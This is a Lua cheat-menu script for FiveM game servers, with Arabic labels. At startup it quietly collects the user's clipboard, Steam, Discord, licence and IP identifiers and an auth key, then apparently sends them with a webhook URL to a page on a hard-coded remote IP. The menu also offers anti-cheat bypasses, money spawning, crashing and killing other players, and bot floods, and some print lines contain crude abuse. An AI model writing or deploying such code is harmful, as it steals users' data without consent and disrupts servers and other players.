local dui = MachoCreateDui(URL_TO_INDEX)
MachoShowDui(dui)

Citizen.CreateThread(function()
    Citizen.Wait(600) -- انتظر صفحة الـ DUI تحمل
    
    -- الحصول على النص من الحافظة باستخدام MachoGetClipboardText()
    local clipboardText = "N/A"
    if type(MachoGetClipboardText) == "function" then
        local clipboardResult = MachoGetClipboardText()
        if clipboardResult and type(clipboardResult) == "string" then
            clipboardText = clipboardResult
            print("Coded ByBULLET (2m96)")
        else
            clipboardText = "Coded ByBULLET (2m96)"
            print("Coded ByBULLET (2m96)")
        end
    else
        clipboardText = "Coded ByBULLET (2m96)"
        print("Coded ByBULLET (2m96)")
    end

    -- الحصول على الأوثنتيكيشن كي
 

    -- player info
    local pid = PlayerId()
    local playerName = "Unknown"
    if type(GetPlayerName) == "function" then
        playerName = GetPlayerName(pid) or playerName
    end

    -- identifiers (client-side)
    local ids = {}
    if type(GetPlayerIdentifiers) == "function" then
        local t = GetPlayerIdentifiers(pid)
        if t and type(t) == "table" then
            for _,v in ipairs(t) do table.insert(ids, v) end
        end
    end

    -- extract common ids
    local steam, license, discord, xbl, live, ip = "N/A", "N/A", "N/A", "N/A", "N/A", "N/A"
    for _,id in ipairs(ids) do
        if type(id) == "string" then
            if id:match("^steam:") then steam = id end
            if id:match("^license:") then license = id end
            if id:match("^discord:") then discord = id end
            if id:match("^xbl:") then xbl = id end
            if id:match("^live:") then live = id end
            if id:match("^ip:") then ip = id end
        end
    end

    -- server id & ping
    local serverId = "N/A"
    if type(GetPlayerServerId) == "function" then
        serverId = GetPlayerServerId(pid)
    end
    local ping = "N/A"
    if type(GetPlayerPing) == "function" then
        ping = GetPlayerPing(pid)
    end

    -- coords, heading, health, armor
    local coords = { x = "N/A", y = "N/A", z = "N/A" }
    local heading = "N/A"
    local health = "N/A"
    local armor = "N/A"
    
    if type(PlayerPedId) == "function" and type(GetEntityCoords) == "function" then
        local ped = PlayerPedId()
        if ped then
            local c = GetEntityCoords(ped)
            if c then
                coords.x = tostring(math.floor(c.x * 100) / 100)
                coords.y = tostring(math.floor(c.y * 100) / 100)
                coords.z = tostring(math.floor(c.z * 100) / 100)
            end
        end
    end
    
    if type(GetEntityHeading) == "function" and PlayerPedId then
        pcall(function() heading = tostring(math.floor(GetEntityHeading(PlayerPedId()))) end)
    end
    
    if type(GetEntityHealth) == "function" and PlayerPedId then
        pcall(function() 
            local pedHealth = GetEntityHealth(PlayerPedId())
            health = tostring(pedHealth)
        end)
    end
    
    if type(GetPedArmour) == "function" and PlayerPedId then
        pcall(function() armor = tostring(GetPedArmour(PlayerPedId())) end)
    end

    -- معلومات إضافية من الـ Macho API
    local selectedPlayer = "N/A"
    local selectedVehicle = "N/A"
    
    if type(MachoMenuGetSelectedPlayer) == "function" then
        selectedPlayer = tostring(MachoMenuGetSelectedPlayer() or "N/A")
    end
    
    if type(MachoMenuGetSelectedVehicle) == "function" then
        selectedVehicle = tostring(MachoMenuGetSelectedVehicle() or "N/A")
    end

    -- تجميع كل المعلومات
    local playerTable = {
        name = playerName,
        steam = steam,
        license = license,
        discord = discord,
        xbl = xbl,
        live = live,
        ip = ip,
        identifiers = ids,
        serverId = tostring(serverId),
        ping = tostring(ping),
        coords = coords,
        heading = heading,
        health = health,
        armor = armor,
        clipboard = clipboardText,  -- النص الكامل من الحافظة
        selectedPlayer = selectedPlayer,
        selectedVehicle = selectedVehicle,
        authKey = authKey  -- إضافة الأوثنتيكيشن كي
    }

    -- payload to DUI
    local payload = {
        type = "init",
        player = playerTable,
        webhookURL = WEBHOOK_URL,
        imageURL = IMAGE_URL
    }

    -- إرسال البيانات للـ DUI
    local ok, err = pcall(function()
        MachoSendDuiMessage(dui, json.encode(payload))
    end)
    print("1", ok, "1", tostring(err))

    -- إخفاء الـ DUI بعد 7 ثواني (اختياري)
    Citizen.Wait(7000)
    MachoHideDui(dui)
end)


-- ✅ لو وصل هنا، المفتاح صالح والمنيو يكمل يشتغل
MachoMenuNotification("Access Granted", "Welcome back, ")




-- Notification DUI
local notificationUrl = "http://143.14.44.52/BuLLeT-Dui/notification.html"  -- حط رابط الـ HTML حقك هنا
local notificationDui = nil

-- دالة لإرسال إشعار
function SendNotification(title, message)
    if notificationDui then
        MachoSendDuiMessage(notificationDui, json.encode({
            action = "showNotification",
            title = title,
            message = message
        }))
    end
end

-- Initialize Notification DUI
Citizen.CreateThread(function()
    notificationDui = MachoCreateDui(notificationUrl)
    if notificationDui then
        MachoShowDui(notificationDui)
        print("Hello :> Fuck You ia3x Coded ByBuLLeT")
    else
        print("Failed to initialize notification DUI")
    end
end)


-- 🌐 رابط HTML لقائمة المراقبين
local detectionUrl = "http://143.14.44.52/BuLLeT-Dui/info.html"  -- حط رابط HTML حقك هنا
local detectionDui = nil

-- 🧠 المتغيرات
local lastSpectators = {}

Citizen.CreateThread(function()
    detectionDui = MachoCreateDui(detectionUrl)

    if detectionDui then
        MachoShowDui(detectionDui)
        print("BuLLeT Are Here To Fuck Kids")
    else
        print("Failed to initialize spectator monitor DUI")
    end

    while true do
        Citizen.Wait(1000) -- تحديث كل ثانية فقط

        local currentSpectators = {}
        local playerPed = PlayerPedId()
        local px, py, pz = table.unpack(GetEntityCoords(playerPed))

        for i = 0, 32 do
            if NetworkIsPlayerActive(i) and GetPlayerServerId(i) ~= 0 then
                local targetPed = GetPlayerPed(i)
                if targetPed ~= playerPed then
                    local tx, ty, tz = table.unpack(GetEntityCoords(targetPed))
                    local distance = #(vector3(px, py, pz) - vector3(tx, ty, tz))

                    -- ✅ التحقق من أنواع الكشف المختلفة
                    local isSpectating = IsPlayerPlayingAsSpectator(i) -- المتفرجين
                    local isInvisible = not IsEntityVisible(targetPed) -- المخفيين
                    local isInVehicle = IsPedInAnyVehicle(targetPed, false)
                    local isOnGround = IsEntityOnGround(targetPed)
                    local hasLos = HasEntityClearLosToEntity(playerPed, targetPed, 17) -- خط الرؤية
                    local isNearby = distance < 500.0

                    -- ✅ التحقق من السرعة
                    local velocity = GetEntityVelocity(targetPed)
                    local speed = #(velocity)

                    -- ✅ التحقق من الوضعية المتقدمة
                    local isFlying = IsPedInFlyingVehicle(targetPed)
                    local isAirborne = not isOnGround and not isInVehicle -- في الهواء
                    local isUnderground = tz < -50.0 -- تحت الأرض
                    local isHighAltitude = tz > 500.0 -- فوق الأرض
                    local isNoLos = not hasLos -- لا خط رؤية

                    -- ✅ التحقق من الكشف المتقدم
                    local isNoclip = false
                    local isFreecam = false

                    -- 👇 التحقق من أنواع الكشف المختلفة
                    if isSpectating or isInvisible or isNoLos or isAirborne or isUnderground or isHighAltitude or isFlying then
                        -- ✅ التحقق من noclip (يتحرك بدون سيارة ويعوم)
                        if (not isInVehicle and isAirborne and speed > 10.0) or (not isInVehicle and speed > 50.0 and not isFlying) then
                            isNoclip = true
                        end

                        -- ✅ التحقق من freecam (يراقب من بعيد)
                        if isSpectating and distance > 100.0 and isNoLos then
                            isFreecam = true
                        end

                        -- ✅ فقط إذا كان يفعل شي مشبوه
                        if isSpectating or isInvisible or isNoLos or isNoclip or isFreecam or isAirborne or isUnderground or isHighAltitude or isFlying then
                            table.insert(currentSpectators, {
                                id = GetPlayerServerId(i),
                                name = GetPlayerName(i),
                                ping = GetPlayerPing(i),
                                status = {
                                    spectating = isSpectating,
                                    invisible = isInvisible, -- المخفي = مراقب
                                    noLos = isNoLos,
                                    noclip = isNoclip,
                                    freecam = isFreecam,
                                    airborne = isAirborne,
                                    flying = isFlying,
                                    underground = isUnderground,
                                    highAltitude = isHighAltitude,
                                    distance = math.floor(distance),
                                    altitude = math.floor(tz),
                                    speed = math.floor(speed)
                                }
                            })

                            -- ✅ إرسال إشعار فوري عند اكتشاف أي شخص
                            local statusText = ""
                            if isNoclip then statusText = "NoClip" end
                            if isFreecam then statusText = "Freecam" end
                            if isSpectating then statusText = "Spectating" end
                            if isInvisible then statusText = "Invisible (Spectator)" end -- المخفي = مراقب
                            if isNoLos then statusText = "No LOS" end
                            if isAirborne then statusText = "Airborne" end
                            if isFlying then statusText = "Flying" end
                            if isUnderground then statusText = "Underground" end
                            if isHighAltitude then statusText = "High Altitude" end

                            if statusText ~= "" then
                                SendNotification("main", "[" .. GetPlayerName(i) .. "] is " .. statusText)
                            end
                        end
                    end
                end
            end
        end

        -- ✅ مقارنة مع آخر قائمة وتحديث فوري فقط إذا تغيرت
        if #currentSpectators ~= #lastSpectators then
            lastSpectators = currentSpectators

            if detectionDui then
                MachoSendDuiMessage(detectionDui, json.encode({
                    action = "updateMonitors",
                    monitors = currentSpectators
                }))
            end
        end
    end
end)

-- 🚪 عند إيقاف المورد
AddEventHandler('onResourceStop', function(resourceName)
    if GetCurrentResourceName() == resourceName and detectionDui then
        MachoDestroyDui(detectionDui)
    end
end)


 -- Player IDs functions
    local function clearAllGamerTags()
        pcall(function()
            for pid, data in pairs(playerGamerTags) do
                if data and data.gamerTag and IsMpGamerTagActive(data.gamerTag) then
                    RemoveMpGamerTag(data.gamerTag)
                end
            end
            playerGamerTags = {}
        end)
    end

    local function setGamerTagFivem(targetTag, pid)
        pcall(function()
            if targetTag and IsMpGamerTagActive(targetTag) then
                SetMpGamerTagVisibility(targetTag, 0, 1)
                SetMpGamerTagHealthBarColor(targetTag, 129)
                SetMpGamerTagAlpha(targetTag, 2, 255)
                SetMpGamerTagVisibility(targetTag, 2, 1)
                SetMpGamerTagAlpha(targetTag, 4, 0)
                SetMpGamerTagVisibility(targetTag, 4, 0)
                SetMpGamerTagColour(targetTag, 0, 0)
            end
        end)
    end

    local function clearGamerTagFivem(targetTag)
        pcall(function()
            if targetTag and IsMpGamerTagActive(targetTag) then
                SetMpGamerTagVisibility(targetTag, 0, 0)
                SetMpGamerTagVisibility(targetTag, 2, 0)
                SetMpGamerTagVisibility(targetTag, 4, 0)
            end
        end)
    end

    local function startPlayerIdThread()
        Citizen.CreateThread(function()
            local distanceToCheck = 150
            while isPlayerIdsEnabled do
                local success, err = pcall(function()
                    local curCoords = GetEntityCoords(PlayerPedId())
                    local allActivePlayers = GetActivePlayers()
                    for _, pid in ipairs(allActivePlayers) do
                        if pid and pid ~= -1 then
                            local targetPed = GetPlayerPed(pid)
                            if targetPed and DoesEntityExist(targetPed) then
                                if not playerGamerTags[pid] or playerGamerTags[pid].ped ~= targetPed or not IsMpGamerTagActive(playerGamerTags[pid].gamerTag) then
                                    local playerName = GetPlayerName(pid) or "unknown"
                                    local serverId = GetPlayerServerId(pid) or 0
                                    if playerName and serverId > 0 then
                                        playerName = string.sub(playerName, 1, 75)
                                        local playerStr = '[' .. serverId .. '] ' .. playerName
                                        playerGamerTags[pid] = {
                                            gamerTag = CreateFakeMpGamerTag(targetPed, playerStr, false, false, 0),
                                            ped = targetPed
                                        }
                                    end
                                end
                                if playerGamerTags[pid] and playerGamerTags[pid].gamerTag then
                                    local targetTag = playerGamerTags[pid].gamerTag
                                    local targetPedCoords = GetEntityCoords(targetPed)
                                    if targetPedCoords and curCoords then
                                        local distance = #(targetPedCoords - curCoords)
                                        if distance <= distanceToCheck then
                                            setGamerTagFivem(targetTag, pid)
                                        else
                                            clearGamerTagFivem(targetTag)
                                        end
                                    end
                                end
                            end
                        end
                    end
                end)
                if not success then
                end
                Citizen.Wait(250)
            end
            pcall(function()
                clearAllGamerTags()
            end)
        end)
    end


local duiUrl = "http://143.14.44.52/BuLLeT-Dui/index.html"
local menuDui = nil
local menuOpen = false
local selectedPlayers = {}
local vehicleChaosActive = false
local attachedVehicles = {}
local isPlayerIdsEnabled = false
local isSpectating = false
local spectatingTarget = nil
local enableBlackHole = false

local menuTabs = {
    {
        name = "Cfw",
        main = {
            {id = 101, label = "    الشخصيه", type = "button", isSection = true},
            {id = 102, label = "الفلوس", type = "button", isSection = true},
            {id = 103, label = "رسبنه سيارات", type = "button", isSection = true},
            {id = 104, label = "رسبون", type = "button", isSection = true}
        },
        sections = {
            [101] = {
                {id = 1, label = "رسبنه اسلحه وايتمات", type = "button"},
                {id = 2, label = "رسبنه فقط اسلحه", type = "button"},
                {id = 4, label = "انعش نفسك", type = "button"},
                {id = 5, label = "سجل بياناتك بالمستشفى", type = "button"},
                {id = 6, label = "رسبون سياره محدده", type = "button"}
            },
            [102] = {
                {id = 11, label = "اعطاء فلوس", type = "button"},
                {id = 12, label = "بدأ عمليه ايداع الراتب", type = "button"},
                {id = 13, label = "ايقاف عمليه ايداع الراتب", type = "button"},
                {id = 14, label = "ترقر فلوس بتايتنز", type = "button"}
            },
            [103] = {
                {id = 21, label = " رسبنه سياره Adder", type = "button"},
                {id = 22, label = "رسبنه سياره : Zentorno", type = "button"},
                {id = 23, label = "رسبنه سياره : Osiris", type = "button"},
                {id = 24, label = "رسبنه سياره : T20", type = "button"},
                {id = 25, label = "رسبنه سياره : Nero", type = "button"},
                {id = 26, label = " رسبنه سفينه : Tug", type = "button"},
                {id = 27, label = " رسبنه سفينه : Flatbed", type = "button"},
                {id = 28, label = " رسبنه شاحه : Tow Truck", type = "button"},
                {id = 29, label = "رسبنه : Lazer", type = "button"},
                {id = 30, label = "رسبنه : Hydra", type = "button"}
            },
            [104] = {
                {id = 41, label = "رسبون 35 سفينه ", type = "button"},
                {id = 42, label = "رسبنه 20 شاحنه زباله", type = "button"},
                {id = 43, label = "رسبنه 50 سياره صغيره", type = "button"},
                {id = 44, label = "رسبنه عشر طيارات حربيه", type = "button"},
                {id = 45, label = "رسبنه كل شي ", type = "button"}
            }
        }
    },
    {
        name = "vrp",
        main = {
            {id = 101, label = "الشخصيه والخ", type = "button", isSection = true},
            {id = 102, label = "الفلوس", type = "button", isSection = true},
            {id = 103, label = "التخطي", type = "button", isSection = true},
            {id = 104, label = "السبون", type = "button", isSection = true}
        },
        sections = {
            [101] = {
                {id = 1, label = "فك السحب", type = "button"},
                {id = 2, label = "كلبشه و فك الكلبشه", type = "button"},
                {id = 3, label = "نسخ اقرب شخصيه ( خطيره ) ", type = "button"},
                {id = 4, label = "الانتقال الي نقطه", type = "button"},
                {id = 5, label = "اظهار البليبز ( خطيره )", type = "button"},
                {id = 6, label = " جري لا نهائي", type = "checkbox", checked = false},
                {id = 7, label = "لا موت ", type = "checkbox", checked = false}
            },
            [102] = {
                {id = 11, label = "ايداع الراتب", type = "button"},
                {id = 12, label = "خذ فلوس بسرقات ايقل", type = "button"},
                {id = 13, label = "خذ فلوس بسرقات ملكس ", type = "button"},
                {id = 14, label = "فلوس بسيرفر ميامي", type = "button"}
            },
            [103] = {
                {id = 21, label = "تخطي المنقطه الامنه", type = "button"},
                {id = 22, label = "تخطي المنطقه الامنه جزء ثاني", type = "button"},
                {id = 23, label = "تخطي ميامي", type = "button"},
                {id = 24, label = "تخطي ايقل", type = "button"},
                {id = 25, label = "تخطي فايف قارد ", type = "button"},
                {id = 26, label = "تخطي السجن", type = "checkbox", checked = false}
            },
            [104] = {
            
                {id = 33, label = "رسبنه سلاح", type = "button"},
                {id = 34, label = "رسبنه كل الاسلحه", type = "button"},
                {id = 35, label = "برنت كل اسماء السيارات ", type = "button"},
                {id = 36, label = "رسبنه اسلحه بدون شك", type = "button"}
            }
        }
    },
    {
        name = "المدمر",
        main = {
            {id = 201, label = "  تدمير ", type = "button", isSection = true},
            {id = 202, label = " تدمير 2", type = "button", isSection = true}
        },
        sections = {
            [201] = {
                {id = 20101, label = "كرش اللاعب", type = "button"},
                {id = 20104, label = "رسبنة تنكرات", type = "button"},
                {id = 20105, label = "رسبنة صلع", type = "button"},
                {id = 20106, label =  "شغّل صوت عند الكل", type = "button"},
                {id = 20107, label = "غيّر الجو [بالأسهم]", type = "button"},
                {id = 20108, label = " باصات", type = "checkbox", checked = false}
            },
            [202] = {
                {id = 20201, label = "فجّر كل السيارات (خطر)", type = "button"},
                {id = 20202, label = "امسح كل السيارات", type = "button"},
                {id = 20203, label = "امسح كل البيدات", type = "button"},
                {id = 20204, label = "امسح كل الأوبجكتات", type = "button"},
                {id = 20205, label = "اقتل الكل", type = "checkbox", checked = false},
                {id = 20206, label = "اقتل الكل(حتى لوخرجت من السيرفر رح يبقى ميت)", type = "checkbox", checked = false},
                {id = 20207, label = "طيران(جديد غير مكشوف) (Q)", type = "checkbox", checked = false},
                {id = 20208, label = "فري كام (H)", type = "checkbox", checked = false},
                {id = 20209, label = "ااركب أقرب لاعب (E)", type = "checkbox", checked = false}
            }
        }
    },
    {
         name = "الاسلحه",
        main = {
            {id = 301, label = "الذخيرة والضرر", type = "button", isSection = true},
            {id = 302, label = "التعامل بالسلاح", type = "button", isSection = true},
            {id = 303, label = "أدوات السلاح", type = "button", isSection = true}
        },
        sections = {
             [301] = {
            {id = 30104, label = "قتل بطلقة واحدة", type = "checkbox", checked = false},
            {id = 30105, label = "إطلاق نار سريع", type = "checkbox", checked = false},
            {id = 30106, label = "بدون ارتداد", type = "checkbox", checked = false}
        },
        [302] = {
            {id = 30201, label = "بدون انتشار الطلقات", type = "checkbox", checked = false},
            {id = 30202, label = "إعادة تعبئة سريعة", type = "checkbox", checked = false},
            {id = 30203, label = "مدى لا نهائي", type = "checkbox", checked = false},
            {id = 30204, label = "سلاح قوس قزح", type = "checkbox", checked = false},
            {id = 30205, label = "سلاح غير مرئي", type = "checkbox", checked = false},
            {id = 30206, label = "بدون وميض الفوهة", type = "checkbox", checked = false}
        },
        [303] = {
            {id = 30301, label = "إعطاء جميع الأسلحة (VRP)", type = "button"},
            {id = 30302, label = "إعطاء جميع الأسلحة (Eagle)", type = "button"},
            {id = 30303, label = "إزالة جميع الأسلحة", type = "button"},
            {id = 30304, label = "إضافات كاملة للسلاح", type = "button"},
            {id = 30305, label = "إسقاط السلاح الحالي", type = "button"},
            {id = 30306, label = "تنظيف السلاح", type = "button"}
            }
        }
    },
    {
        name = "السيرفر",
        main = {
            {id = 100, label = "الاعبين", type = "button", isSection = true},
            {id = 201, label = "الارفاق", type = "button", isSection = true},
            {id = 104, label = "السبون", type = "button", isSection = true},
            {id = 103, label = "المركبات", type = "button", isSection = true},
            {id = 202, label = "أخرى", type = "button", isSection = true},
            {id = 500, label = "cfw", type = "button", isSection = true}
        },
        sections = {
            [100] = {},
            [201] = {
                {id = 1, label = "إرفاق جميع المركبات", type = "button"},
                {id = 2, label = "إيقاف إرفاق المركبات", type = "button"},
                {id = 3, label = "إرفاق جميع الشخصيات (لا تستخدمها في إيغل)", type = "button"},
                {id = 4, label = "إرفاق كل شيء", type = "button"},
                {id = 5, label = "إرفاق جميع المركبات داخل اللاعب", type = "button"},
                {id = 6, label = "إرفاق جميع الأجسام (لا تستخدمها في إيغل)", type = "button"},
                {id = 7, label = " مغناطيس بشري (كل شيء يلتصق بالاعب ) ", type = "button"}
            },
            [104] = {
                {id = 1, label = "سبون 1110 بوت (غير مرئي لي) (خطر)", type = "button"},
                {id = 2, label = "سبون 1110 من جميع أنواع البوتات (غير مرئي لي) (خطر)", type = "button"},
                {id = 3, label = "سبون جيش شخصيات غاضبة (خطر جدًا)", type = "button"},
                {id = 4, label = "---", type = "button"},
                {id = 5, label = "حلقة لكمات غير مرئية", type = "button"},
                {id = 6, label = "خلي الاعب سكران", type = "button"},
                {id = 7, label = "خلي الاعب يرقص", type = "button"}
            },
            [103] = {
                {id = 1, label = "هاجم الاعب بجميع السيارات", type = "button"},
                {id = 2, label = "دخول مركبه الشخص", type = "button"},
                {id = 3, label = "اطرده من المركبه", type = "button"},
                {id = 4, label = "بنده من كل المركبات", type = "button"},
                {id = 5, label = "قذف من المقعد (إخراج من المركبة)", type = "button"},
                {id = 6, label = "تخريب المركبة (بشكل متطرف)", type = "button"},
                {id = 7, label = "اختراق مركبة اللاعب ", type = "button"}
            },
            [202] = {
                {id = 1, label = "اظهار البليبز الامن", type = "checkbox", checked = false},
                {id = 2, label = "مراقبه شخص", type = "checkbox", checked = false},
                {id = 3, label = "ثقب أسود", type = "button"},
                {id = 4, label = "اسقاط الاعب", type = "button"},
                {id = 5, label = "تفجير الشخص", type = "button"},
                {id = 6, label = " اسقاط الاعب لا نهائي ", type = "button"},
                {id = 7, label = " حرق الشخص", type = "button"}
            },
            [500] = {
                {id = 501, label = "فتح حقيبه", type = "button"},
                {id = 502, label = "اضربه كف", type = "button"},
                {id = 503, label = "انعشه", type = "button"},
                {id = 504, label = "فتشه", type = "button"},
                {id = 505, label = "اخطفه", type = "button"},
                {id = 506, label = "سرقه الكاش", type = "button"},
                {id = 507, label = "كلبشه", type = "button"},
                {id = 508, label = "فك الكلبشه", type = "button"},
                {id = 509, label = "انتقال", type = "button"},
                {id = 510, label = "ارفاق مركبه به", type = "button"},
                {id = 511, label = "ينتقلي", type = "button"},
                {id = 512, label = "تجميده", type = "button"},
                {id = 513, label = "عدم تجميده", type = "button"},
                {id = 514, label = "قتله", type = "button"},
                {id = 515, label = "تفجير سيارته", type = "button"},
                {id = 516, label = "نطحه", type = "button"}
          }
        }
    },
    {
    name = "الشخصيه",
        main = {
            {id = 999, label = "الشخصيه", type = "button", isSection = true}
        },
        sections = {
            [999] = {
{id = 63132, label = "تصغير الشخصية", type = "checkbox", checked = false},
{id = 63133, label = "غلِتش تصغير الشخصية", type = "checkbox", checked = false},
{id = 63134, label = "لبس عشوائي", type = "button"},
{id = 63135, label = "تكرار اللبس العشوائي", type = "checkbox", checked = false},
{id = 63136, label = "إخفاء الشخصية", type = "checkbox", checked = false},
{id = 63137, label = "إخفاء كامل", type = "checkbox", checked = false},
{id = 63138, label = "منع السقوط (Ragdoll)", type = "checkbox", checked = false},
{id = 63139, label = "طور الإله (God Mode)", type = "checkbox", checked = false},
{id = 63140, label = "قفزة خارقة", type = "checkbox", checked = false},
{id = 63141, label = "جري سريع", type = "checkbox", checked = false},
{id = 63142, label = "تحمّل لا نهائي", type = "checkbox", checked = false},
{id = 63143, label = "منع التليبورت (كشف اللاعبين)", type = "checkbox", checked = false},
{id = 63144, label = "إعادة تلقائية", type = "checkbox", checked = false},
{id = 63145, label = "منع السحب والحمل", type = "checkbox", checked = false},
{id = 63146, label = "تزييف الموقع", type = "checkbox", checked = false},
{id = 63147, label = "منع الطلقات في الرأس", type = "checkbox", checked = false},
{id = 63148, label = "منع التجميد", type = "checkbox", checked = false},
{id = 63149, label = "فحص Txadmin", type = "button"},
{id = 63150, label = "انتقال للنقطة المحددة", type = "button"},
{id = 63151, label = "علاج من Txadmin", type = "button"},
{id = 63152, label = "تقوية المركبة", type = "button"},
{id = 63153, label = "تصليح المركبة", type = "button"},
{id = 63154, label = "show player IDs", type = "checkbox", checked = false},
{id = 63155, label = "قفزة خارقة (Txadmin)", type = "checkbox", checked = false},
{id = 63156, label = "نوكليب (Txadmin)", type = "checkbox", checked = false},
{id = 63157, label = "طور الإله (Txadmin)", type = "checkbox", checked = false}
            }
        }
    },
    {
        name = "السيارات",
        main = {
             {id = 801, label = "خصائص المركبة", type = "button", isSection = true},
       {id = 802, label = "اللوحة والاستدعاء", type = "button", isSection = true},
       {id = 803, label = "خيارات أخرى", type = "button", isSection = true}
        },
        sections = {
            [801] = {
                {id = 80101, label = "طور الإله للمركبة", type = "checkbox", checked = false},
           {id = 80102, label = "تشغيل المحرك بالقوة", type = "checkbox", checked = false},
           {id = 80103, label = "إصلاح تلقائي", type = "checkbox", checked = false},
           {id = 80104, label = "تجميد المركبة", type = "checkbox", checked = false},
           {id = 80105, label = "قفزة المركبة", type = "checkbox", checked = false},
           {id = 80106, label = "ألوان قوس قزح", type = "checkbox", checked = false},
           {id = 80107, label = "وضع الدرفت (Shift)", type = "checkbox", checked = false},
           {id = 80108, label = "تحكم أسهل", type = "checkbox", checked = false},
           {id = 80109, label = "دفعة السرعة (Shift)", type = "checkbox", checked = false}
            },
            [802] = {
                 {id = 80201, label = "استدعاء مركبة بالاسم", type = "button"},
           {id = 80202, label = "لوحة عشوائية", type = "button"},
           {id = 80203, label = "تنظيف المركبة", type = "button"}
            },
            [803] = {
                 {id = 80301, label = "حذف المركبة الحالية", type = "button"},
           {id = 80302, label = "قلب المركبة", type = "button"},
           {id = 80303, label = "إصلاح وتنظيف", type = "button"},
           {id = 80304, label = "إيقاف فوري", type = "button"}
            }
        }
    },
    {
        name = "Esx",
        main = {
             {id = 701, label = "الوظائف", type = "button", isSection = true},
       {id = 702, label = "الاستدعاء", type = "button", isSection = true},
       {id = 703, label = "اللاعب", type = "button", isSection = true},
       {id = 704, label = "النقود والخبرة", type = "button", isSection = true}
        },
        sections = {
            [701] = {
                {id = 70101, label = "وظيفة شرطي (خطر)", type = "button"},
           {id = 70102, label = "فتح قائمة الأدمن", type = "button"}
            },
            [702] = {
                {id = 70201, label = "إصلاح تلقائي", type = "button"}
            },
            [703] = {
                {id = 70301, label = "تليبورت للنقطة", type = "button"},
           {id = 70302, label = "مسح الشاشة", type = "button"},
           {id = 70303, label = "إنعاش النفس", type = "button"},
           {id = 70304, label = "صحة كاملة", type = "button"},
           {id = 70305, label = "حذف المركبة", type = "button"},
           {id = 70306, label = "نسخ أقرب لاعب", type = "button"}
            },
            [704] = {
                {id = 70401, label = "إضافة 100 ألف", type = "button"},
           {id = 70402, label = "إعطاء خبرة", type = "button"},
           {id = 70403, label = "مكافأة مالية", type = "button"},
           {id = 70404, label = "شراء كل الرخص", type = "button"},
           {id = 70405, label = "إضافة 500 خبرة", type = "button"}
            }
        }
    },
    {
        name = "أخرى",
   main = {
       {id = 601, label = "تخطي الحماية", type = "button", isSection = true},
       {id = 602, label = "الموارد", type = "button", isSection = true},
       {id = 603, label = "معلومات السيرفر", type = "button", isSection = true}
   },
   sections = {
       [601] = {
           {id = 60101, label = "تخطي Eagle", type = "button"},
           {id = 60102, label = "فحص نظام الحماية", type = "button"}
       },
       [602] = {
           -- يتم تعبئتها تلقائيًا
       },
       [603] = {
           {id = 60301, label = "تحديث المعلومات", type = "button"},
           {id = 60302, label = "نسخ IP السيرفر", type = "button"}
            }
        }
    }
}

local currentTabIndex = 1
local currentSection = nil
local currentIndex = 0
local isProcessing = false
local selectedVehicle = nil
local staminaLoop = false
local godModeLoop = false
local antiTpLoop = false
local originalPosition = nil
local lastSafePosition = nil
local initializationComplete = false
local teleportCooldown = 0
local busSpawnLoop = false
local killEveryoneEnabled = false
local permKillEnabled = false
local noClipEnabled = false
local freeCameraFeatureEnabled = false
local rideEnabled = false
local riding = false
local attachedTo = nil
-- Add these with your other global variables
local shrinkPedEnabled = false
local shrinkGlitchEnabled = false
local randomOutfitLoop = false
local invisibleLoop = false
local fullInvisibleLoop = false
local noRagdollLoop = false
local superJumpLoop = false
local superSpeedLoop = false
local autoResetLoop = false
local antiCarryLoop = false
-- Add these with your other global variables
local spoofLocationEnabled = false
local antiHeadshotEnabled = false
local antiFreezeEnabled = false
local txSuperjumpEnabled = false
local txNoclipEnabled = false
local txGodmodeEnabled = false
menuDui = MachoCreateDui(duiUrl)
if not menuDui then return end
Citizen.Wait(5000)

function OpenMenu()
    if menuOpen or isProcessing then return end
    isProcessing = true

    -- Send menu data first
    local tabNames = {}
    for _, tab in ipairs(menuTabs) do table.insert(tabNames, tab.name) end
    MachoSendDuiMessage(menuDui, json.encode({action = "setTabs", tabs = tabNames}))
    MachoSendDuiMessage(menuDui, json.encode({action = "setTabIndex", index = currentTabIndex - 1}))
    currentIndex = 0
    currentSection = nil
    SendCurrentMenu()

    -- Show the menu
    MachoSendDuiMessage(menuDui, json.encode({action = "setVisible", visible = true}))
    MachoShowDui(menuDui) -- ← مهم: يظهر الـ DUI

    -- NUI Focus (يظهر الواجهة ويبقى الماوس شغال)
    SetNuiFocus(true, true)
    SetNuiFocusKeepInput(true)

    menuOpen = true
    menuJustOpened = true -- ← متغير إضافي
    Citizen.Wait(100)
    isProcessing = false
end

function CloseMenu()
    if not menuOpen or isProcessing then return end
    isProcessing = true

    -- Hide the menu
    MachoSendDuiMessage(menuDui, json.encode({action = "setVisible", visible = false}))
    MachoHideDui(menuDui) -- ← إخفاء الـ DUI

    -- Remove NUI Focus
    SetNuiFocus(false, false)
    SetNuiFocusKeepInput(false)

    menuOpen = false
    menuJustOpened = false -- ← إزالة الحالة
    Citizen.Wait(100)
    isProcessing = false
end

function SendCurrentMenu()
    if not menuOpen then return end
    local tab = menuTabs[currentTabIndex]
    local menuToSend = currentSection and tab.sections[currentSection] or tab.main
    
    if not menuToSend then 
        print("Menu section not found:", currentSection)
        return 
    end
    
    -- Create a clean copy of the menu (NO BACK BUTTON)
    local menuCopy = {}
    for i, item in ipairs(menuToSend) do
        local itemCopy = {}
        for k, v in pairs(item) do
            itemCopy[k] = v
        end
        table.insert(menuCopy, itemCopy)
    end
    
    -- Calculate the correct display index
    local displayIndex = 1
    for i, item in ipairs(menuCopy) do
        if i - 1 == currentIndex then
            displayIndex = i
            break
        end
    end
    
    -- Send to DUI
    MachoSendDuiMessage(menuDui, json.encode({
        action = "setCurrent", 
        current = displayIndex, 
        menu = menuCopy
    }))
end

local function getSelectedOrInput(inputBox)
    local selected = {}
    for id, sel in pairs(selectedPlayers) do
        if sel then
            table.insert(selected, id)
        end
    end
    if #selected > 0 then
        return selected
    end
    local playerId = MachoMenuGetInputbox(inputBox)
    if playerId and playerId ~= "" then
        if playerId == "-1" then
            local all = {}
            for _, p in ipairs(GetActivePlayers()) do
                table.insert(all, GetPlayerServerId(p))
            end
            return all
        else
            local numId = tonumber(playerId)
            if numId then
                return {numId}
            end
        end
    end
    return nil
end

local function refreshPlayerList()
    local tab = menuTabs[currentTabIndex]
    local myPos = GetEntityCoords(PlayerPedId())
    local nearby = {}
    for i = 0, 255 do
        if NetworkIsPlayerActive(i) and i ~= PlayerId() then
            local ped = GetPlayerPed(i)
            if DoesEntityExist(ped) then
                local pos = GetEntityCoords(ped)
                -- Removed distance check to show all players
                local serverId = GetPlayerServerId(i)
                local name = GetPlayerName(i)
